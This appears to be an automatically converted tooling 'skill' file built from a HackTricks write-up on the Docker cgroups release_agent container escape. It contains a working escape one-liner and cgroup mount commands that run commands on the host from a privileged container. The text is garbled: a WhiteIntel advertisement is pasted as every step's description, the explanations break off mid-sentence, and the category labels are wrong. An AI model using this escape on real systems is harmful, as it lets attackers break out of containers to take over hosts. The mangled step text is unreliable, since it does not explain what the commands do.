---
id: challenge-docker-release-agent-cgroups-escape-b5ac1f
name: Docker release\ agent cgroups escape
description: WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of concept (PoC) demonstrates a method to exploit cgroups by creating a release_agent file and triggeri
category: web
triggers: [docker release agent cgroups escape, path_traversal, unknown, docker, release, agent, cgroups, escape]
tools: [file, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-127569adfe63
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Docker release\ agent cgroups escape

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-127569adfe63.json` (`TECH-A6F9EAE981226648`)
**Source validation:** `imported`

## When to use

- Docker release\ agent cgroups escape
- path_traversal
- Unknown

## Steps

### 1. [WhiteIntel](https://whiteintel.io)

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of

```bash
d=`dirname $(ls -x /s*/fs/c*/*/r* |head -n1)`
mkdir -p $d/w;echo 1 >$d/w/notify_on_release
t=`sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab`
touch /o; echo $t/c >$d/release_agent;echo "#!/bin/sh
$1 >$t/o" >/c;chmod +x /c;sh -c "echo 0 >$d/w/cgroup.procs";sleep 1;cat /o
```

### 2. [WhiteIntel](https://whiteintel.io) (command 2)

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of

```bash
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
```

### 3. [WhiteIntel](https://whiteintel.io) (command 3)

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of

```bash
echo 1 > /tmp/cgrp/x/notify_on_release
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
